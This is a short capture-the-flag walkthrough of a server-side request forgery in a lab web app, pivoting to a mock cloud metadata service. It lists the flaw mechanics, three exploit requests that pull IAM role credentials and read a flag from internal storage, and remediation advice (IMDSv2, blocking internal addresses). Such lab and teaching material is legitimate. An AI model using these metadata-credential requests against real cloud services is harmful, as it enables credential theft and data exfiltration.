# SSRF to Cloud Bucket Loot — Walkthrough

## Vulnerability Mechanics
1. `web` exposes an unvalidated SSRF endpoint `/fetch?url=...` on a container attached to both the edge network and the isolated internal cloud network.
2. `imds.internal` serves mock IAM role credentials without IMDSv2 token protection.
3. The dynamic flag was seeded directly into `storage` at launch via `datastore_init` (`EH_FLAG` does not exist anywhere in `web`'s `/proc/self/environ`).

## Exploitation Steps
1. Enumerate IAM roles via SSRF:
   `GET /fetch?url=http://imds.internal/latest/meta-data/iam/security-credentials/`
2. Fetch credentials for `web-app-s3-reader`:
   `GET /fetch?url=http://imds.internal/latest/meta-data/iam/security-credentials/web-app-s3-reader`
3. Use the returned `Token` and `StorageEndpoint` to read the flag:
   `GET /fetch?url=http://storage:9000/internal-artifacts/flag.txt&token=<Token>`

## Remediation
- Enforce IMDSv2 (`PUT` token + hop limit `1`).
- Block RFC 1918, loopback, and internal cloud metadata resolution in outbound HTTP fetchers.
